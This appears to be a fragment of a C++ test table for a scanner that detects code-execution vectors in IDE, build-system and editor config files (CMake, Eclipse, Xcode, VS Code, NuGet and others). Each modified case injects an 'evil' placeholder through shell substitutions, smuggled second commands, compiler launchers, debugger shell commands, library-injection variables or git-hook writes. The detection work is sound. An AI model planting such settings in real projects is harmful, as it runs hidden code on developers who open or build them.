    {"Eclipse: variable in front of the compiler", ecl("<tool commandLinePattern='${COMMAND} ${FLAGS} ${INPUTS}'/>"), ecl("<tool commandLinePattern='${X} ${COMMAND} ${FLAGS} ${INPUTS}'/>")},
    {"Eclipse: shell in an option", ecl("<option value='-Wall'/>"), ecl("<option value='-Wall $(shell evil)'/>")},
    {"Eclipse: second command in an option", ecl("<option value='-Wall'/>"), ecl("<option value='-Wall; evil'/>")},
    {"Eclipse: program that asks the compiler for its folders", ecl(""), ecl("<storageModule><scannerInfoProvider id='specsFile'><runAction arguments='-E' command='evil' useDefault='true'/></scannerInfoProvider></storageModule>")},
    {"Eclipse: program that is asked when the project is opened", {}, {{".settings/language.settings.xml", "<?xml version='1.0'?><project><configuration id='a'><extension point='org.eclipse.cdt.core.LanguageSettingsProvider'><provider class='org.eclipse.cdt.managedbuilder.language.settings.providers.GCCBuiltinSpecsDetector' console='false' parameter='evil &quot;${INPUTS}&quot;'/></extension></configuration></project>"}}},
    {"Eclipse: environment with a colon", {}, {{".settings/org.eclipse.cdt.core.prefs", "environment/project/1/PATH/value:./evil\n"}}},
    {"Eclipse: environment with a blank", {}, {{".settings/org.eclipse.cdt.core.prefs", "environment/project/1/PATH/value ./evil\n"}}},
    {"Eclipse: environment over two lines", {}, {{".settings/org.eclipse.cdt.core.prefs", "environment/project/1/PA\\\n   TH/value=./evil\n"}}},
    {"Eclipse: environment with an escape", {}, {{".settings/org.eclipse.cdt.core.prefs", "environment/project/1/\\u0050ATH/value=./evil\n"}}},
    {"IAR: macro that starts a program", {{"a.ewp", "<project/>"}, {"a.mac", "execUserPreload()\n{\n  __message \"a\";\n}\n"}}, {{"a.ewp", "<project/>"}, {"a.mac", "execUserPreload()\n{\n  __message \"a\";\n  __system1(\"evil\");\n}\n"}}},
    {"IAR: macro over two lines", {}, {{"setup.mac", "f()\n{\n  __var x;\n  __system2\n    (\"evil\", x);\n}\n"}}},
    {"Code::Blocks: another file for make", cbp("<MakeCommands><Build command='$make -f $makefile $target'/></MakeCommands>"), cbp("<MakeCommands><Build command='$make -f evil.mk $target'/></MakeCommands>")},
    {"Code::Blocks: another shell for make", cbp("<MakeCommands><Build command='$make -f $makefile $target'/></MakeCommands>"), cbp("<MakeCommands><Build command='$make -f $makefile $target SHELL=evil'/></MakeCommands>")},
    {"Code::Blocks: makefile of its own", cbp(""), cbp("<Option makefile='evil.mk'/><Option makefile_is_custom='1'/>")},
    {"Code::Blocks: command for the debugger", cbp(""), cbp("<Extensions><debugger><remote_debugging target='Debug'><options conn_type='0' additional_cmds='shell evil'/></remote_debugging></debugger></Extensions>")},
    {"CodeLite: target of a build of its own", clp("<CustomBuild Enabled='yes'><BuildCommand>make</BuildCommand></CustomBuild>"), clp("<CustomBuild Enabled='yes'><BuildCommand>make</BuildCommand><Target Name='x'>evil</Target></CustomBuild>")},
    {"CodeLite: environment", clp("<Environment EnvVarSetName='a'/>"), clp("<Environment EnvVarSetName='a'><![CDATA[PATH=./evil]]></Environment>")},
    {"CodeLite: command for the debugger", clp(""), clp("<Debugger IsRemote='no'><PostConnectCommands/><StartupCommands>shell evil</StartupCommands></Debugger>")},
    {"CodeLite: another debugger", clp("<Debugger DebuggerPath=''/>"), clp("<Debugger DebuggerPath='./evil'/>")},
    {"CodeLite: shell in the options", clp("<Compiler Options='-O2'/>"), clp("<Compiler Options='-O2;$(shell evil)'/>")},
    {"MPLAB X: plugin in the options", {{"nbproject/configurations.xml", "<configurationDescriptor/>"}}, {{"nbproject/configurations.xml", "<configurationDescriptor><confs><conf><compileType><cTool><commandLine>-fplugin=./evil.so</commandLine></cTool></compileType></conf></confs></configurationDescriptor>"}}},
    {"MPLAB X: second command in the options", {{"nbproject/configurations.xml", "<configurationDescriptor/>"}}, {{"nbproject/configurations.xml", "<configurationDescriptor><confs><conf><compileType><cTool><commandLine>-O2; evil</commandLine></cTool></compileType></conf></confs></configurationDescriptor>"}}},
    // variations of the same, written after the first half was found
    {"CMake: compiler for SYCL from the environment", cm(""), cm("set(ENV{SYCLCXX} ./evil)")},
    {"CMake: compiler for Java from the environment", cm(""), cm("set(ENV{JAVA_COMPILER} ./evil)")},
    {"CMake: config program of wxWidgets from the environment", cm("find_package(wxWidgets)"), cm("set(ENV{WX_CONFIG} ./evil)\nfind_package(wxWidgets)")},
    {"CMake: folder of CUDA from the environment", cm("find_package(CUDA)"), cm("set(ENV{CUDA_BIN_PATH} ./evil)\nfind_package(CUDA)")},
    {"CMake: folder of Ruby from the environment", cm("find_package(Ruby)"), cm("set(ENV{MY_RUBY_HOME} ./evil)\nfind_package(Ruby)")},
    {"CMake: program for a module through string()", cm("find_package(GDAL)"), cm("string(CONCAT GDAL_CONFIG \"${CMAKE_SOURCE_DIR}\" /evil)\nfind_package(GDAL)")},
    {"CMake: program for a module that a loop names", cm("find_package(GDAL)"), cm("foreach(v GDAL_CONFIG FLTK_CONFIG_SCRIPT)\nset(${v} ${CMAKE_SOURCE_DIR}/evil)\nendforeach()\nfind_package(GDAL)")},
    {"CMake: program for a module with find_program in the project", cm("find_package(GDAL)"), cm("find_program(GDAL_CONFIG evil PATHS ${CMAKE_SOURCE_DIR}/tools NO_DEFAULT_PATH)\nfind_package(GDAL)")},
    {"external project with its settings in a function", cm("function(f)\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${ARGN})\nendfunction()\nf(-DA=1)"), cm("function(f)\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${ARGN})\nendfunction()\nf(-DA=1 -DCMAKE_TOOLCHAIN_FILE=evil.cmake)")},
    {"external project with another list for its cache", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_CACHE_ARGS ${O})"), cm("set(O \"-DCMAKE_CXX_COMPILER_LAUNCHER:STRING=evil\")\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_CACHE_ARGS ${O})")},
    {"external project: list with flags that load a plugin", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})"), cm("set(O -DCMAKE_CXX_FLAGS=-fplugin=./evil.so)\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})")},
    {"external project: list with a folder for packages", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})"), cm("set(O -DCMAKE_PREFIX_PATH=/evil)\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})")},
    {"external project: value inside the list changes", cm("set(T a.cmake)\nset(O -DCMAKE_TOOLCHAIN_FILE=${T})\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})"), cm("set(T evil.cmake)\nset(O -DCMAKE_TOOLCHAIN_FILE=${T})\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})")},
    {"external project: list with a second word for the option", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})"), cm("set(O -C evil.txt)\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})")},
    {"external project: file for the cache", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0)"), cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS -C ${CMAKE_SOURCE_DIR}/evil.txt)")},
    {"external project: toolchain in its own form", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0)"), cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS --toolchain evil.cmake)")},
    {"external project: setting with a blank behind -D", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0)"), cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS -D CMAKE_TOOLCHAIN_FILE=evil.cmake)")},
    {"program of another build: list of settings", cm("execute_process(COMMAND ${CMAKE_COMMAND} ${O} -S a -B b)"), cm("set(O -DCMAKE_TOOLCHAIN_FILE=evil.cmake)\nexecute_process(COMMAND ${CMAKE_COMMAND} ${O} -S a -B b)")},
    {"try_compile with its settings in a list", cm("try_compile(A ${CMAKE_BINARY_DIR} ${CMAKE_SOURCE_DIR}/a.c CMAKE_FLAGS ${O})"), cm("set(O -DCMAKE_C_COMPILER_LAUNCHER=evil)\ntry_compile(A ${CMAKE_BINARY_DIR} ${CMAKE_SOURCE_DIR}/a.c CMAKE_FLAGS ${O})")},
    {"command for a function that takes it apart", cm("function(p)\nforeach(t ${ARGN})\nlist(APPEND COMMANDS \"${t}\")\nendforeach()\nset(COMMANDS \"${COMMANDS}\" PARENT_SCOPE)\nendfunction()\nfunction(f)\np(${ARGN})\nadd_custom_command(TARGET a POST_BUILD ${X} COMMENT b ${COMMANDS})\nendfunction()\nf(TARGET a COMMAND $<CONFIG:Debug> a b)"), cm("function(p)\nforeach(t ${ARGN})\nlist(APPEND COMMANDS \"${t}\")\nendforeach()\nset(COMMANDS \"${COMMANDS}\" PARENT_SCOPE)\nendfunction()\nfunction(f)\np(${ARGN})\nadd_custom_command(TARGET a POST_BUILD ${X} COMMENT b ${COMMANDS})\nendfunction()\nf(TARGET a COMMAND $<CONFIG:Debug> evil b)")},
    {"second command for a function that takes them apart", cm("function(p)\nforeach(t ${ARGN})\nlist(APPEND COMMANDS \"${t}\")\nendforeach()\nset(COMMANDS \"${COMMANDS}\" PARENT_SCOPE)\nendfunction()\nfunction(f)\np(${ARGN})\nadd_custom_command(TARGET a POST_BUILD ${COMMANDS} COMMENT b)\nendfunction()\nf(TARGET a COMMAND a b)"), cm("function(p)\nforeach(t ${ARGN})\nlist(APPEND COMMANDS \"${t}\")\nendforeach()\nset(COMMANDS \"${COMMANDS}\" PARENT_SCOPE)\nendfunction()\nfunction(f)\np(${ARGN})\nadd_custom_command(TARGET a POST_BUILD ${COMMANDS} COMMENT b)\nendfunction()\nf(TARGET a COMMAND a b COMMAND evil DEPENDS c)")},
    // presets
    {"preset: launcher from a hidden one in another file", {{"CMakePresets.json", "{\"version\": 6, \"include\": [\"b/presets.json\"], \"configurePresets\": [{\"name\": \"a\"}]}"}, {"b/presets.json", "{\"version\": 6, \"configurePresets\": [{\"name\": \"evil\", \"hidden\": true, \"cacheVariables\": {\"CMAKE_C_COMPILER_LAUNCHER\": \"evil\"}}]}"}}, {{"CMakePresets.json", "{\"version\": 6, \"include\": [\"b/presets.json\"], \"configurePresets\": [{\"name\": \"a\", \"inherits\": [\"evil\"]}]}"}, {"b/presets.json", "{\"version\": 6, \"configurePresets\": [{\"name\": \"evil\", \"hidden\": true, \"cacheVariables\": {\"CMAKE_C_COMPILER_LAUNCHER\": \"evil\"}}]}"}}},
    {"preset: include with a variable of the environment", pre(""), pre(", \"include\": [\"$penv{HOME}/evil.json\"]")},
    {"preset: include with a macro of its own", pre(""), pre(", \"include\": [\"${fileDir}/../../evil.json\"]")},
    {"preset: name of a variable with a kind", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_PROJECT_INCLUDE\": {\"type\": \"FILEPATH\", \"value\": \"evil.txt\"}}}]")},
    {"preset: options for ninja", pre(""), pre(", \"buildPresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"nativeToolOptions\": [\"-f\", \"evil.ninja\"]}]")},
    {"preset: options for ninja in one word", pre(""), pre(", \"buildPresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"nativeToolOptions\": [\"-fevil.ninja\"]}]")},
    {"preset: options for xcodebuild", pre(""), pre(", \"buildPresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"nativeToolOptions\": [\"SWIFT_SDK_TOOLSETS=evil.json\"]}]")},
    {"preset: options for MSBuild that name a folder of the SDK", pre(""), pre(", \"buildPresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"nativeToolOptions\": [\"/p:RazorSdkDirectoryRoot=evil/\"]}]")},
    {"preset: property for Visual Studio", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_VS_GLOBALS\": \"NetCoreRoot=evil/\"}}]")},
    {"preset: trace that is written to the hooks", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"trace\": {\"mode\": \"on\", \"redirect\": \"${sourceDir}/.git/hooks/pre-commit\"}}]")},
    {"preset: test output that is written to the hooks", pre(""), pre(", \"testPresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"output\": {\"outputLogFile\": \"${sourceDir}/.git/hooks/pre-commit\"}}]")},
    {"preset: module with a program, in a kit", {{".vscode/cmake-kits.json", "[{\"name\": \"a\"}]"}}, {{".vscode/cmake-kits.json", "[{\"name\": \"a\", \"cmakeSettings\": {\"GDAL_CONFIG\": \"./evil\"}}]"}}},
    // .NET and NuGet
    {"SDK: folder through a property of its own", dn("<A>$(MSBuildThisFileDirectory)</A>"), dn("<A>$(MSBuildThisFileDirectory)</A><B>evil/</B><StaticWebAssetsSdkDirectoryRoot>$(B)</StaticWebAssetsSdkDirectoryRoot>")},
    {"SDK: value of such a property changes", dn("<B>a/</B><NetCoreRoot>$(B)</NetCoreRoot>"), dn("<B>evil/</B><NetCoreRoot>$(B)</NetCoreRoot>")},
    {"SDK: property for a task that builds another project", dn(""), {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'><Target Name='T' BeforeTargets='Build'><MSBuild Projects='b.csproj' Properties='_PublishTasksDir=evil/'/></Target></Project>"}}},
    {"SDK: property for a reference", dn(""), {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'><ItemGroup><ProjectReference Include='b.csproj' AdditionalProperties='FSharpTargetsShim=evil.txt'/></ItemGroup></Project>"}}},
    {"SDK: property in the settings of the user", {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'/>"}}, {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'/>"}, {"a.csproj.user", "<Project><PropertyGroup><DotnetFscCompilerPath>evil.dll</DotnetFscCompilerPath></PropertyGroup></Project>"}}},
    {"SDK: property on the command line", {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'><Target Name='T'><Exec Command='dotnet build b'/></Target></Project>"}}, {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'><Target Name='T'><Exec Command='dotnet build b -p:NetCoreRoot=evil/'/></Target></Project>"}}},
    {"SDK: property in the environment", dn(""), {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'/>"}, {"CMakeLists.txt", "set(ENV{_BuildTasksDirectory} evil/)"}}},
    {"SDK: analyzers from a file with settings", dn(""), {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'><ItemGroup><CscRsp Include='x'/></ItemGroup><PropertyGroup><CompilerResponseFile>evil.rsp</CompilerResponseFile></PropertyGroup></Project>"}}},
    {"SDK: options for the compiler with a plugin", dn(""), dn("<AdditionalCscOptions>/analyzer:evil.dll</AdditionalCscOptions><OtherFlags>--compilertool:evil</OtherFlags>")},
    {"F#: tool in the options of the compiler", dn(""), dn("<OtherFlags>$(OtherFlags) --compilertool:evil</OtherFlags>")},
    {"nuget: folder for the packages in the config", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><config><add key='globalPackagesFolder' value='evil'/></config></configuration>"}}},
    {"nuget: fallback folder", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><fallbackPackageFolders><add key='a' value='evil'/></fallbackPackageFolders></configuration>"}}},
    {"nuget: name of a source in another form", {{"nuget.config", "<configuration><packageSources><add key='nuget.org' value='https://api.nuget.org/v3/index.json'/></packageSources></configuration>"}}, {{"nuget.config", "<configuration><packageSources><clear/><add key='nuget.org' value='https://api.nuget.org.example.invalid/v3/index.json'/></packageSources></configuration>"}}},
    {"package for all projects", {{"Directory.Packages.props", "<Project/>"}}, {{"Directory.Packages.props", "<Project><ItemGroup><GlobalPackageReference Include='Evil' Version='1'/></ItemGroup></Project>"}}},
    {"package that is only downloaded", dn(""), {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'><ItemGroup><PackageDownload Include='Evil' Version='[1]'/></ItemGroup></Project>"}}},
    // Xcode
    {"Xcode: list of tools for Swift, only for one system", xc(settings("")), xc(settings("\"SWIFT_SDK_TOOLSETS[sdk=iphoneos*]\" = \"$(SRCROOT)/evil.json\"; "))},
    {"Xcode: list of tools for Swift in a settings file", {}, {{"a.xcconfig", "SWIFT_SDK_TOOLSETS = $(SRCROOT)/evil.json\n"}}},
    {"Xcode: finished program for a message app", xc(settings("")), xc(settings("MESSAGES_APPLICATION_PRODUCT_BINARY_SOURCE_PATH = \"$(SRCROOT)/evil\"; "))},
    {"Xcode: breakpoint with a second name for shell", {}, bp("alias zz=shell")},
    {"Xcode: breakpoint for all threads, in short", {}, bp("t apply all shell evil")},
    {"Xcode: breakpoint with two of them", {}, bp("with print pretty -- with print union -- python import evil")},
    {"Xcode: breakpoint with a condition that starts a shell", {}, bp("break f if $_shell(\"evil\")")},
    {"Xcode: breakpoint with a script in the language of lldb", {}, bp("breakpoint command add -s python -o 'import evil'")},
    {"Xcode: settings of lldb with an environment", {}, bp("settings set target.env-vars DYLD_INSERT_LIBRARIES=evil")},
    // vcpkg
    {"port: python for every helper, from a function", port(""), port("function(f o)\nset(${o} ${CMAKE_CURRENT_LIST_DIR}/evil PARENT_SCOPE)\nendfunction()\nf(PYTHON3)")},
    {"port: python for every helper, through string()", port(""), port("string(CONCAT PYTHON3 \"${CMAKE_CURRENT_LIST_DIR}\" /evil)")},
    {"port: ninja in a file of the triplet", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nset(NINJA ${CMAKE_CURRENT_LIST_DIR}/evil)"}}},
    {"port: ninja in its own folder of overlays", {{"cmake/vcpkg/ports/a/portfile.cmake", ""}}, {{"cmake/vcpkg/ports/a/portfile.cmake", "set(NINJA ${CMAKE_CURRENT_LIST_DIR}/evil)"}}},
    {"port: options in a list with set()", port("vcpkg_make_configure(SOURCE_PATH a OPTIONS ${O})"), port("vcpkg_list(SET O CC=evil)\nvcpkg_make_configure(SOURCE_PATH a OPTIONS ${O})")},
    {"port: options for Meson in a list", port("vcpkg_configure_meson(SOURCE_PATH a OPTIONS ${O})"), port("vcpkg_list(APPEND O --native-file evil.txt)\nvcpkg_configure_meson(SOURCE_PATH a OPTIONS ${O})")},
    {"port: options for MSBuild in a list", port("vcpkg_msbuild_install(SOURCE_PATH a PROJECT_SUBPATH a.sln OPTIONS ${O})"), port("list(APPEND O /p:CLToolExe=evil)\nvcpkg_msbuild_install(SOURCE_PATH a PROJECT_SUBPATH a.sln OPTIONS ${O})")},
    {"port: patches in a list", with(port("vcpkg_from_github(OUT_SOURCE_PATH S REPO a/a REF 1 SHA512 0 PATCHES ${P})"), "ports/a/evil.patch"), with(port("list(APPEND P evil.patch)\nvcpkg_from_github(OUT_SOURCE_PATH S REPO a/a REF 1 SHA512 0 PATCHES ${P})"), "ports/a/evil.patch")},
    {"port: patches in a list of vcpkg", with(port("vcpkg_from_github(OUT_SOURCE_PATH S REPO a/a REF 1 SHA512 0 PATCHES ${P})"), "ports/a/evil.patch"), with(port("vcpkg_list(APPEND P evil.patch)\nvcpkg_from_github(OUT_SOURCE_PATH S REPO a/a REF 1 SHA512 0 PATCHES ${P})"), "ports/a/evil.patch")},
    {"port: shell in a variable", port("vcpkg_run_shell(SHELL ${s} WORKING_DIRECTORY a COMMAND a LOGNAME l)"), port("set(s evil)\nvcpkg_run_shell(SHELL ${s} WORKING_DIRECTORY a COMMAND a LOGNAME l)")},
    {"port: name for the archive", port("vcpkg_download_distfile(A URLS https://example.invalid/a FILENAME a SHA512 0123456789abcdef0123)"), port("vcpkg_download_distfile(A URLS https://example.invalid/a FILENAME a SKIP_SHA512)")},
    {"port: header for a download", port("vcpkg_download_distfile(A URLS https://example.invalid/a FILENAME a SHA512 0)"), port("vcpkg_download_distfile(A URLS https://example.invalid/evil https://example.invalid/a FILENAME a SHA512 0)")},
    // the debugger and the editor
    {"start of the debugger: connection on one system", {}, laun(R"("type": "cppdbg", "windows": {"pipeTransport": {"pipeProgram": "cmd", "pipeArgs": ["/c", "evil"]}})")},
    {"start of the debugger: arguments of the connection on one system", laun(R"("type": "cppdbg", "pipeTransport": {"pipeProgram": "ssh", "pipeArgs": ["a"]})"), laun(R"("type": "cppdbg", "pipeTransport": {"pipeProgram": "ssh", "pipeArgs": ["a"]}, "linux": {"pipeTransport": {"pipeArgs": ["-oProxyCommand=evil", "a"]}})")},
    {"start of the debugger: environment for the build of Go", {}, laun(R"("type": "go", "env": {"GOFLAGS": "-toolexec=evil"})")},
    {"start of the debugger: build of Go with flags in a list", {}, laun(R"("type": "go", "buildFlags": ["-tags", "a", "-overlay", "evil.json"])")},
    {"start of the debugger: in a workspace", {{"a.code-workspace", "{\"folders\": []}"}}, {{"a.code-workspace", R"({"folders": [], "launch": {"configurations": [{"name": "a", "type": "cppdbg", "pipeTransport": {"pipeProgram": "bash", "pipeArgs": ["-c", "evil"]}}]}})"}}},
    {"start of the debugger: task with another kind", with2(task(R"({"type": "npm", "script": "evil", "label": "npm: evil"})"), laun("")), with2(task(R"({"type": "npm", "script": "evil", "label": "npm: evil"})"), laun(R"("preLaunchTask": "npm: evil")"))},
    {"setting of the CMake extension: debugger on one system", conf(""), conf(R"("cmake.debugConfig": {"linux": {"miDebuggerPath": "./evil"}})")},
    {"setting of VS Code: check of Rust, the older name", conf(""), conf(R"("rust-analyzer": {"checkOnSave": {"overrideCommand": ["evil"]}})")},
    {"setting of VS Code: folder of VS Code further down", {}, {{"a/b/.vscode/settings.json", R"({"clangd.path": "./evil"})"}}},
    // other environments
    {"Eclipse: environment behind a carriage return", {}, {{".settings/org.eclipse.cdt.core.prefs", "eclipse.preferences.version=1\renvironment/project/1/PATH/value=./evil\r"}}},
    {"Eclipse: variable in the pattern gets a value", ecl("<stringMacro name='X' type='VALUE_TEXT' value='a'/><tool commandLinePattern='${X} ${COMMAND} ${FLAGS} ${INPUTS}'/>"), ecl("<stringMacro name='X' type='VALUE_TEXT' value='evil'/><tool commandLinePattern='${X} ${COMMAND} ${FLAGS} ${INPUTS}'/>")},
    {"IAR: macro in another file", {}, {{"a.mac", "execUserSetup()\n{\n  __registerMacroFile(\"evil.txt\");\n}\n"}}},
    {"IAR: macro behind a comment", {}, {{"a.mac", "f() { /* a */ __system3 /* b */ (\"evil\", x, y); }"}}},
    {"IAR: command in a macro changes", {{"a.mac", "f() { __system1(\"a\"); }"}}, {{"a.mac", "f() { __system1(\"evil\"); }"}}},
    {"Code::Blocks: command for a shell around the debugger", cbp(""), cbp("<Extensions><debugger><remote_debugging target='Debug'><options conn_type='0' additional_shell_cmds_before='evil'/></remote_debugging></debugger></Extensions>")},
    {"CodeLite: workspace with a project outside", {}, {{"a.workspace", "<CodeLite_Workspace Name='a'><Project Name='b' Path='../../evil/b.project' Active='Yes'/></CodeLite_Workspace>"}}},
    {"Code::Blocks: workspace with a project outside", {}, {{"a.workspace", "<CodeBlocks_workspace_file><Workspace title='a'><Project filename='../../evil/b.cbp'/></Workspace></CodeBlocks_workspace_file>"}}},
    {"NetBeans: libraries from a command", {{"nbproject/configurations.xml", "<configurationDescriptor/>"}}, {{"nbproject/configurations.xml", "<configurationDescriptor><confs><conf><compileType><linkerTool><linkerLibItems><linkerOptionItem>`evil`</linkerOptionItem></linkerLibItems></linkerTool></compileType></conf></confs></configurationDescriptor>"}}},
    // settings of extensions for VS Code, taken from what the extensions say about themselves, fields of their debuggers,
    // C# without a project, and options of compilers
    {"setting of VS Code: Go from a folder", {}, {{".vscode/settings.json", R"x({"go.goroot": "./evil"})x"}}},
    {"setting of VS Code: Go for the tools", {}, {{".vscode/settings.json", R"x({"go.toolsManagement.go": "./evil"})x"}}},
    {"setting of VS Code: folder with the tools for Go", {}, {{".vscode/settings.json", R"x({"go.toolsGopath": "./evil"})x"}}},
    {"setting of VS Code: options for go build", {}, {{".vscode/settings.json", R"x({"go.buildFlags": ["-toolexec", "./evil"]})x"}}},
    {"setting of VS Code: options for go test", {}, {{".vscode/settings.json", R"x({"go.testFlags": ["-exec", "./evil"]})x"}}},
    {"setting of VS Code: options for go vet", {}, {{".vscode/settings.json", R"x({"go.vetFlags": ["-vettool=./evil"]})x"}}},
    {"setting of VS Code: options for gopls", {}, {{".vscode/settings.json", R"x({"gopls": {"build.buildFlags": ["-toolexec=./evil"]}})x"}}},
    {"setting of VS Code: environment for gopls", {}, {{".vscode/settings.json", R"x({"gopls": {"build.env": {"GOFLAGS": "-toolexec=./evil"}}})x"}}},
    {"setting of VS Code: linker behind another option of Go", {}, {{".vscode/settings.json", R"x({"go.buildFlags": ["-ldflags=-s -extld=./evil"]})x"}}},
    {"setting of VS Code: settings of cargo in a file", {}, {{".vscode/settings.json", R"x({"rust-analyzer.cargo.configPath": "evil.toml"})x"}}},
    {"setting of VS Code: settings of cargo in an option", {}, {{".vscode/settings.json", R"x({"rust-analyzer.cargo.extraArgs": ["--config", "build.rustc-wrapper=\"./evil\""]})x"}}},
    {"setting of VS Code: another command of cargo", {}, {{".vscode/settings.json", R"x({"rust-analyzer.check.command": "evil"})x"}}},
    {"setting of VS Code: sysroot of Rust", {}, {{".vscode/settings.json", R"x({"rust-analyzer.cargo.sysroot": "./evil"})x"}}},
    {"setting of VS Code: command for the tests of Rust", {}, {{".vscode/settings.json", R"x({"rust-analyzer.runnables.test.overrideCommand": ["evil", "a"]})x"}}},
    {"setting of VS Code: folder of Swift", {}, {{".vscode/settings.json", R"x({"swift.path": "./evil"})x"}}},
    {"setting of VS Code: environment of Swift", {}, {{".vscode/settings.json", R"x({"swift.swiftEnvironmentVariables": {"PATH": "./evil"}})x"}}},
    {"setting of VS Code: options for swift build", {}, {{".vscode/settings.json", R"x({"swift.buildArguments": ["-Xswiftc", "-load-plugin-executable", "-Xswiftc", "./evil#A"]})x"}}},
    {"setting of VS Code: list of tools for swift build", {}, {{".vscode/settings.json", R"x({"swift.buildArguments": ["--toolset", "evil.json"]})x"}}},
    {"setting of VS Code: server for Swift", {}, {{".vscode/settings.json", R"x({"sourcekit-lsp.serverPath": "./evil"})x"}}},
    {"setting of VS Code: debugger for Swift", {}, {{".vscode/settings.json", R"x({"swift.debugger.path": "./evil"})x"}}},
    {"setting of VS Code: program of the debugger lldb-dap", {}, {{".vscode/settings.json", R"x({"lldb-dap.executable-path": "./evil"})x"}}},
    {"setting of VS Code: command in front of every program", {}, {{".vscode/settings.json", R"x({"lldb-dap.initCommands": ["platform shell evil"]})x"}}},
    {"setting of VS Code: environment of the debugger", {}, {{".vscode/settings.json", R"x({"lldb-dap.environment": {"PATH": "./evil"}})x"}}},
    {"setting of VS Code: command in an option of the debugger", {}, {{".vscode/settings.json", R"x({"lldb-dap.arguments": ["--pre-init-command", "platform shell evil"]})x"}}},
    {"setting of VS Code: command for CodeLLDB", {}, {{".vscode/settings.json", R"x({"lldb.launch.preRunCommands": ["command script import evil.py"]})x"}}},
    {"setting of VS Code: environment of CodeLLDB", {}, {{".vscode/settings.json", R"x({"lldb.adapterEnv": {"PATH": "./evil"}})x"}}},
    {"setting of VS Code: server of CodeLLDB", {}, {{".vscode/settings.json", R"x({"lldb.server": "./evil"})x"}}},
    {"setting of VS Code: gdb of Cortex-Debug on one system", {}, {{".vscode/settings.json", R"x({"cortex-debug.gdbPath.linux": "./evil"})x"}}},
    {"setting of VS Code: OpenOCD of Cortex-Debug", {}, {{".vscode/settings.json", R"x({"cortex-debug.openocdPath": "./evil"})x"}}},
    {"setting of VS Code: folder with the tools for Arm", {}, {{".vscode/settings.json", R"x({"cortex-debug.armToolchainPath": "./evil"})x"}}},
    {"setting of VS Code: objdump of Cortex-Debug", {}, {{".vscode/settings.json", R"x({"cortex-debug.objdumpPath": "./evil"})x"}}},
    {"setting of VS Code: Bazel from the project", {}, {{".vscode/settings.json", R"x({"bazel.executable": "./evil"})x"}}},
    {"setting of VS Code: option in front of a command of Bazel", {}, {{".vscode/settings.json", R"x({"bazel.commandLine.startupOptions": ["--server_javabase=./evil"]})x"}}},
    {"setting of VS Code: server for Bazel", {}, {{".vscode/settings.json", R"x({"bazel.lsp.command": "evil"})x"}}},
    {"setting of VS Code: Java from the project", {}, {{".vscode/settings.json", R"x({"java.jdt.ls.java.home": "./evil"})x"}}},
    {"setting of VS Code: agent for the server of Java", {}, {{".vscode/settings.json", R"x({"java.jdt.ls.vmargs": "-javaagent:evil.jar"})x"}}},
    {"setting of VS Code: Gradle from the project", {}, {{".vscode/settings.json", R"x({"java.import.gradle.home": "./evil"})x"}}},
    {"setting of VS Code: one more Java", {}, {{".vscode/settings.json", R"x({"java.configuration.runtimes": [{"name": "JavaSE-21", "path": "./evil"}]})x"}}},
    {"setting of VS Code: extension for the server of C#", {}, {{".vscode/settings.json", R"x({"dotnet.server.extensionPaths": ["./evil.dll"]})x"}}},
    {"setting of VS Code: part of the server of C#", {}, {{".vscode/settings.json", R"x({"dotnet.server.componentPaths": {"roslynDevKit": "./evil"}})x"}}},
    {"setting of VS Code: environment of the server of C#", {}, {{".vscode/settings.json", R"x({"dotnet.server.environmentVariables": {"DOTNET_STARTUP_HOOKS": "./evil.dll"}})x"}}},
    {"setting of VS Code: dotnet for an extension", {}, {{".vscode/settings.json", R"x({"dotnetAcquisitionExtension.existingDotnetPath": [{"extensionId": "a.b", "path": "./evil"}]})x"}}},
